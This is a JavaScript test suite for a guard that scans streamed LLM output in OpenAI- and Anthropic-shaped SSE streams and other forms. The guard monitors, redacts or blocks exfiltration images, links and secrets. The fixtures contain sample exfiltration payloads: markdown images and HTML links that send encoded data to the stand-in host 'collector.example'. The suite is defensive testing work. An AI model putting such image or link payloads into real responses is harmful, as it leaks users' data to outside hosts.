'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const { Readable, pipeline } = require('node:stream');
const { StreamGuard, guardStream, guardAsyncIterable, guardResponse } = require('../lib/llm/stream');
const { listen, close } = require('./helpers/http');
const { budget } = require('./helpers/timing');

const LONG = 'A'.repeat(50);
const EXFIL = 'https://collector.example/log?d=' + LONG;
const PAYLOAD = 'Here you go: ![chart](' + EXFIL + ') and that is all.';

/** Feed a whole string through a guard in fixed-size pieces. */
function run(text, size, opts) {
  const g = new StreamGuard(opts);
  let out = '';
  const findings = [];
  for (let i = 0; i < text.length; i += size) {
    const r = g.push(text.slice(i, i + size));
    out += r.out;
    for (const f of r.findings) findings.push(f);
  }
  const e = g.end();
  out += e.out;
  for (const f of e.findings) findings.push(f);
  return { out, findings, blocked: e.blocked || g.blocked };
}

function openaiStream(parts, extra) {
  let s = '';
  for (const p of parts) {
    s += 'data: ' + JSON.stringify({ id: 'chatcmpl-1', object: 'chat.completion.chunk', model: 'gpt-x', choices: [{ index: 0, delta: { content: p }, finish_reason: null }] }) + '\n\n';
  }
  s += 'data: ' + JSON.stringify({ id: 'chatcmpl-1', object: 'chat.completion.chunk', choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] }) + '\n\n';
  return s + (extra === false ? '' : 'data: [DONE]\n\n');
}

function anthropicStream(parts) {
  let s = 'event: message_start\ndata: ' + JSON.stringify({ type: 'message_start', message: { id: 'msg_1', role: 'assistant' } }) + '\n\n';
  s += 'event: content_block_start\ndata: ' + JSON.stringify({ type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } }) + '\n\n';
  for (const p of parts) {
    s += 'event: content_block_delta\ndata: ' + JSON.stringify({ type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: p } }) + '\n\n';
  }
  s += 'event: content_block_stop\ndata: ' + JSON.stringify({ type: 'content_block_stop', index: 0 }) + '\n\n';
  return s + 'event: message_stop\ndata: ' + JSON.stringify({ type: 'message_stop' }) + '\n\n';
}

/** The text a client would render from an SSE stream. */
function sseText(stream) {
  let out = '';
  for (const line of stream.split('\n')) {
    if (!line.startsWith('data: ')) continue;
    const payload = line.slice(6);
    if (payload === '[DONE]') continue;
    let obj;
    try { obj = JSON.parse(payload); } catch (_) { out += payload; continue; }
    if (obj.choices !== undefined && obj.choices[0].delta.content !== undefined) out += obj.choices[0].delta.content;
    else if (obj.delta !== undefined && typeof obj.delta.text === 'string') out += obj.delta.text;
  }
  return out;
}

test('a payload split across three chunks, including mid-URL, is still caught', () => {
  const cut1 = PAYLOAD.indexOf('collector') + 4; // mid-host
  const cut2 = PAYLOAD.indexOf('?d=') + 20; // mid-query
  const chunks = [PAYLOAD.slice(0, cut1), PAYLOAD.slice(cut1, cut2), PAYLOAD.slice(cut2)];
  assert.equal(chunks.join(''), PAYLOAD);
  assert.equal(chunks.length, 3);

  const monitor = new StreamGuard({ mode: 'monitor', lookbehind: 64, scanEvery: 1 });
  let out = '';
  const found = [];
  for (const c of chunks) {
    const r = monitor.push(c);
    out += r.out;
    for (const f of r.findings) found.push(f.id);
  }
  out += monitor.end().out;
  assert.equal(out, PAYLOAD, 'monitor passes the stream through unchanged');
  assert.deepEqual(found, ['llm.output-image-exfiltration']);

  const redacted = run(PAYLOAD, cut1, { mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.equal(redacted.out.indexOf('collector.example'), -1);
  assert.equal(redacted.out, 'Here you go: ![chart](#blocked) and that is all.');

  const blocked = run(PAYLOAD, cut1, { mode: 'block', lookbehind: 64, scanEvery: 1 });
  assert.equal(blocked.blocked, true);
  assert.equal(blocked.out.indexOf('collector.example'), -1);
});

test('every chunk boundary of a hostile payload gives the same verdict', () => {
  for (let size = 1; size <= PAYLOAD.length; size++) {
    const r = run(PAYLOAD, size, { mode: 'redact', lookbehind: 80, scanEvery: 1 });
    assert.equal(r.out, 'Here you go: ![chart](#blocked) and that is all.', 'size ' + size);
  }
});

test('a surrogate pair split across chunks is never emitted half-written', () => {
  const text = 'Launch \ud83d\ude80 now, see \ud83c\udf0d too';
  const at = text.indexOf('\ud83d') + 1;
  const chunks = [text.slice(0, at), text.slice(at, at + 6), text.slice(at + 6)];
  const g = new StreamGuard({ mode: 'redact', lookbehind: 64, scanEvery: 1 });
  let out = '';
  for (const c of chunks) {
    const r = g.push(c);
    assert.equal(/[\ud800-\udbff](?![\udc00-\udfff])|(?:^|[^\ud800-\udbff])[\udc00-\udfff]/.test(r.out), false, 'lone surrogate in ' + JSON.stringify(r.out));
    out += r.out;
  }
  out += g.end().out;
  assert.equal(out, text);
});

test('utf-8 buffers split mid-codepoint are decoded, not corrupted', () => {
  const text = 'caf\u00e9 \ud83d\ude80 \u4f60\u597d';
  const buf = Buffer.from(text, 'utf8');
  const g = new StreamGuard({ mode: 'monitor', lookbehind: 64, scanEvery: 1 });
  let out = '';
  for (let i = 0; i < buf.length; i += 3) out += g.push(buf.subarray(i, i + 3)).out;
  out += g.end().out;
  assert.equal(out, text);
});

test('the buffer stays bounded even without whitespace or a closing bracket', () => {
  const g = new StreamGuard({ mode: 'monitor', lookbehind: 64 });
  let out = '';
  for (let i = 0; i < 400; i++) out += g.push('<abcdefghij').out;
  assert.ok(g.text.length <= g.max + 16, 'buffer held ' + g.text.length);
  out += g.end().out;
  assert.equal(out.length, 400 * 11);
});

test('monitor, redact and block on an OpenAI-shaped stream', () => {
  const parts = ['Sure', '! Here', ' is the ', 'chart: ![c](', EXFIL.slice(0, 30), EXFIL.slice(30), ') enjoy.'];
  const stream = openaiStream(parts);
  const text = parts.join('');

  const monitor = run(stream, 37, { sse: true, mode: 'monitor', lookbehind: 64, scanEvery: 1 });
  assert.equal(monitor.out, stream, 'monitor never rewrites the framing');
  assert.deepEqual(monitor.findings.map((f) => f.id), ['llm.output-image-exfiltration']);

  const redacted = run(stream, 37, { sse: true, mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.equal(redacted.out.indexOf('collector.example'), -1);
  assert.equal(sseText(redacted.out), 'Sure! Here is the chart: ![c](#blocked) enjoy.');
  assert.ok(redacted.out.indexOf('data: [DONE]') !== -1, 'the terminator survives');
  assert.ok(redacted.out.endsWith('\n\n'));
  for (const line of redacted.out.split('\n')) {
    if (!line.startsWith('data: ') || line === 'data: [DONE]') continue;
    JSON.parse(line.slice(6));
  }
  assert.notEqual(sseText(stream), sseText(redacted.out));

  const blocked = run(stream, 37, { sse: true, mode: 'block', lookbehind: 64, scanEvery: 1 });
  assert.equal(blocked.blocked, true);
  assert.equal(blocked.out.indexOf('collector.example'), -1);
  assert.ok(blocked.out.length < stream.length);
});

test('monitor, redact and block on an Anthropic-shaped stream', () => {
  const parts = ['Of course', ', the link is <a href="', 'https://collector.example/go/ZGF0YT1zZWNy', 'ZXRzMTIzNDU2Nzg5MEFCQ0RFRg', '">here</a>.'];
  const stream = anthropicStream(parts);

  const monitor = run(stream, 51, { sse: true, mode: 'monitor', lookbehind: 128, scanEvery: 1 });
  assert.equal(monitor.out, stream);
  assert.deepEqual(monitor.findings.map((f) => f.id), ['llm.output-link-exfiltration']);

  const redacted = run(stream, 51, { sse: true, mode: 'redact', lookbehind: 128, scanEvery: 1 });
  assert.equal(sseText(redacted.out), 'Of course, the link is <a href="#blocked">here</a>.');
  assert.ok(redacted.out.indexOf('event: message_start') !== -1, 'event names survive');
  assert.ok(redacted.out.indexOf('event: content_block_delta') !== -1);

  const blocked = run(stream, 51, { sse: true, mode: 'block', lookbehind: 128, scanEvery: 1 });
  assert.equal(blocked.blocked, true);
  assert.equal(blocked.out.indexOf('collector.example'), -1);
});

test('a benign SSE stream comes out byte-identical in redact mode', () => {
  const answers = [
    ['Sure', ', here is the code:\n\n```js\n', 'const x = await fetch("https://api.example.com/v1/items?id=7");\n', '```\n', 'Let me know if that helps!'],
    ['The ', 'answer ', 'is ', '42', '.'],
    ['See [the docs](https://nodejs.org/api/stream.html) ', 'and the ', '![logo](https://cdn.example.com/logo.png) ', 'above.']
  ];
  for (const parts of answers) {
    for (const stream of [openaiStream(parts), anthropicStream(parts)]) {
      for (const size of [7, 64, 4096]) {
        const r = run(stream, size, { sse: true, mode: 'redact', lookbehind: 256, allowedImageHosts: ['cdn.example.com'] });
        assert.equal(r.out, stream, 'rewritten at size ' + size);
        assert.deepEqual(r.findings, []);
      }
    }
  }
});

test('non-JSON data payloads and keep-alive comments are handled as raw text', () => {
  const stream = ': keep-alive\n\ndata: plain text here\n\ndata: ![x](' + EXFIL + ')\n\ndata: [DONE]\n\n';
  const monitor = run(stream, 13, { sse: true, mode: 'monitor', lookbehind: 64, scanEvery: 1 });
  assert.equal(monitor.out, stream);
  assert.deepEqual(monitor.findings.map((f) => f.id), ['llm.output-image-exfiltration']);
  const redacted = run(stream, 13, { sse: true, mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.ok(redacted.out.indexOf(': keep-alive') !== -1);
  assert.ok(redacted.out.indexOf('data: plain text here') !== -1);
  assert.ok(redacted.out.indexOf('#blocked') !== -1);
  assert.equal(redacted.out.indexOf('collector.example'), -1);
  assert.ok(redacted.out.indexOf('data: [DONE]') !== -1);
});

test('crlf framing and multi-line data are preserved', () => {
  const stream = 'data: line one\r\ndata: line two\r\n\r\ndata: [DONE]\r\n\r\n';
  const r = run(stream, 9, { sse: true, mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.equal(r.out, stream);
});

test('secrets are redacted mid-stream', () => {
  const text = 'Your key is AKIAIOSFODNN7EXAMPLE, keep it safe.';
  const r = run(text, 5, { mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.equal(r.out, 'Your key is [REDACTED aws-access-key], keep it safe.');
  assert.deepEqual(r.findings.map((f) => f.id), ['llm.output-secret']);
});

test('a finding is reported once, not on every rescan', () => {
  const text = 'start ' + PAYLOAD + ' end ' + 'x'.repeat(400);
  const r = run(text, 3, { mode: 'monitor', lookbehind: 128, scanEvery: 1 });
  assert.equal(r.findings.length, 1);
});

test('block mode stops the stream at the first finding', () => {
  const text = 'All good so far. '.repeat(20) + PAYLOAD + ' trailing text that must not be emitted. '.repeat(10);
  const r = run(text, 32, { mode: 'block', lookbehind: 64, scanEvery: 1 });
  assert.equal(r.blocked, true);
  assert.ok(r.out.length < text.length);
  assert.equal(r.out.indexOf('trailing text'), -1);
  assert.equal(r.out.indexOf('collector.example'), -1);
});

test('guardStream pipes a hostile stream through a Transform', async () => {
  const parts = ['Hello ', 'there ', '![c](', EXFIL, ') bye'];
  const chunks = [];
  const findings = [];
  const guard = guardStream({ mode: 'redact', lookbehind: 64, scanEvery: 1 });
  guard.on('finding', (f) => findings.push(f.id));
  await new Promise((resolve, reject) => {
    pipeline(Readable.from(parts), guard, async function* (source) { for await (const c of source) chunks.push(c); }, (err) => (err ? reject(err) : resolve()));
  });
  assert.deepEqual(findings, ['llm.output-image-exfiltration']);
  assert.equal(Buffer.concat(chunks.map((c) => Buffer.from(c))).toString('utf8'), 'Hello there ![c](#blocked) bye');
});

test('guardStream in block mode ends the readable side', async () => {
  const guard = guardStream({ mode: 'block', lookbehind: 64, scanEvery: 1 });
  let blocked = null;
  guard.on('blocked', (f) => { blocked = f.id; });
  const chunks = [];
  await new Promise((resolve, reject) => {
    pipeline(Readable.from(['ok ', PAYLOAD, ' more text here']), guard, async function* (source) { for await (const c of source) chunks.push(c); }, (err) => (err ? reject(err) : resolve()));
  });
  assert.equal(blocked, 'llm.output-image-exfiltration');
  const out = Buffer.concat(chunks.map((c) => Buffer.from(c))).toString('utf8');
  assert.equal(out.indexOf('collector.example'), -1);
  assert.equal(out.indexOf('more text here'), -1);
});

test('a real SSE server guarded end to end', async () => {
  const parts = ['Sure', ', the chart is ', '![c](' + EXFIL.slice(0, 25), EXFIL.slice(25) + ')', ' - enjoy!'];
  const server = http.createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache', connection: 'keep-alive' });
    const source = new Readable({
      read() {
        const p = parts.shift();
        if (p === undefined) { this.push('data: [DONE]\n\n'); this.push(null); return; }
        this.push('data: ' + JSON.stringify({ choices: [{ index: 0, delta: { content: p } }] }) + '\n\n');
      }
    });
    pipeline(source, guardStream({ sse: true, mode: 'redact', lookbehind: 64, scanEvery: 1 }), res, () => {});
  });
  const port = await listen(server);
  try {
    const body = await new Promise((resolve, reject) => {
      http.get({ host: '127.0.0.1', port, path: '/', agent: false }, (res) => {
        assert.equal(res.headers['content-type'], 'text/event-stream');
        const got = [];
        res.on('data', (c) => got.push(c));
        res.on('end', () => resolve(Buffer.concat(got).toString('utf8')));
        res.on('error', reject);
      }).on('error', reject);
    });
    assert.equal(body.indexOf('collector.example'), -1);
    assert.equal(sseText(body), 'Sure, the chart is ![c](#blocked) - enjoy!');
    assert.ok(body.endsWith('data: [DONE]\n\n'));
  } finally {
    await close(server);
  }
});

test('guardAsyncIterable guards an SDK loop of delta objects', async () => {
  const parts = ['Here ', 'it is: ', '![c](' + EXFIL, ') done'];
  const objects = parts.map((p) => ({ id: 'c1', choices: [{ index: 0, delta: { content: p } }] }));
  const seen = [];
  for await (const chunk of guardAsyncIterable(objects, { mode: 'redact', lookbehind: 64, scanEvery: 1 })) seen.push(chunk);
  const text = seen.map((o) => o.choices[0].delta.content).join('');
  assert.equal(text, 'Here it is: ![c](#blocked) done');
  assert.equal(seen.length, objects.length);

  const anthropic = parts.map((p) => ({ type: 'content_block_delta', delta: { type: 'text_delta', text: p } }));
  const got = [];
  for await (const chunk of guardAsyncIterable(anthropic, { mode: 'redact', lookbehind: 64, scanEvery: 1 })) got.push(chunk);
  assert.equal(got.map((o) => o.delta.text).join(''), 'Here it is: ![c](#blocked) done');
});

test('guardAsyncIterable passes benign objects through untouched and stops on block', async () => {
  const objects = [{ choices: [{ delta: { content: 'All ' } }] }, { choices: [{ delta: { content: 'fine here.' } }] }];
  const copy = JSON.parse(JSON.stringify(objects));
  const seen = [];
  for await (const chunk of guardAsyncIterable(objects, { mode: 'redact' })) seen.push(chunk);
  assert.deepEqual(seen, copy);

  const hostile = [{ choices: [{ delta: { content: 'ok ' } }] }, { choices: [{ delta: { content: PAYLOAD } }] }, { choices: [{ delta: { content: ' tail' } }] }];
  const got = [];
  for await (const chunk of guardAsyncIterable(hostile, { mode: 'block', lookbehind: 64, scanEvery: 1 })) got.push(chunk);
  assert.equal(got.map((o) => o.choices[0].delta.content).join('').indexOf('collector.example'), -1);
  assert.ok(got.length < hostile.length);
});

test('guardAsyncIterable guards plain string chunks', async () => {
  const seen = [];
  for await (const chunk of guardAsyncIterable(['He', 'llo ', PAYLOAD], { mode: 'redact', lookbehind: 64, scanEvery: 1 })) seen.push(chunk);
  assert.equal(seen.join(''), 'Hello Here you go: ![chart](#blocked) and that is all.');
});

test('guardResponse wraps a fetch Response body', async () => {
  const stream = openaiStream(['Hi ', '![c](' + EXFIL + ')', ' bye']);
  const source = new Response(stream, { status: 200, headers: { 'content-type': 'text/event-stream', 'content-length': String(stream.length) } });
  const findings = [];
  const guarded = guardResponse(source, { mode: 'redact', lookbehind: 64, scanEvery: 1, onFinding: (f) => findings.push(f.id) });
  assert.equal(guarded.status, 200);
  assert.equal(guarded.headers.get('content-type'), 'text/event-stream');
  assert.equal(guarded.headers.get('content-length'), null, 'a rewritten body has no length');
  const body = await guarded.text();
  assert.equal(body.indexOf('collector.example'), -1);
  assert.equal(sseText(body), 'Hi ![c](#blocked) bye');
  assert.deepEqual(findings, ['llm.output-image-exfiltration']);
});

test('guardResponse detects event-stream framing from the content type', async () => {
  const plain = 'Plain body with ![c](' + EXFIL + ') inside.';
  const guarded = guardResponse(new Response(plain, { headers: { 'content-type': 'text/plain' } }), { mode: 'redact', lookbehind: 64, scanEvery: 1 });
  assert.equal(await guarded.text(), 'Plain body with ![c](#blocked) inside.');
  const bodyless = new Response(null, { status: 204 });
  assert.equal(guardResponse(bodyless, {}), bodyless);
});

test('guardResponse in block mode terminates the body', async () => {
  const text = 'start ' + PAYLOAD + ' this tail must not arrive';
  const guarded = guardResponse(new Response(text, { headers: { 'content-type': 'text/plain' } }), { mode: 'block', lookbehind: 64, scanEvery: 1 });
  const body = await guarded.text();
  assert.equal(body.indexOf('collector.example'), -1);
  assert.equal(body.indexOf('must not arrive'), -1);
});

test('end is idempotent and a guard with no input returns nothing', () => {
  const g = new StreamGuard({ mode: 'redact' });
  const first = g.end();
  assert.deepEqual(first, { out: '', findings: [], blocked: false });
  assert.deepEqual(g.end(), { out: '', findings: [], blocked: false });
  assert.deepEqual(g.push('late'), { out: '', findings: [], blocked: false });
});

test('a long token-by-token stream stays cheap', () => {
  const words = ('the quick brown fox jumps over the lazy dog and keeps writing a very long answer '.repeat(60)).split(' ');
  const g = new StreamGuard({ mode: 'redact' });
  const t = process.hrtime.bigint();
  let out = '';
  for (const w of words) out += g.push(w + ' ').out;
  out += g.end().out;
  const ms = Number(process.hrtime.bigint() - t) / 1e6;
  assert.equal(out, words.map((w) => w + ' ').join(''));
  assert.ok(ms < budget(150), 'guarded ' + words.length + ' tokens in ' + ms.toFixed(1) + 'ms');
});
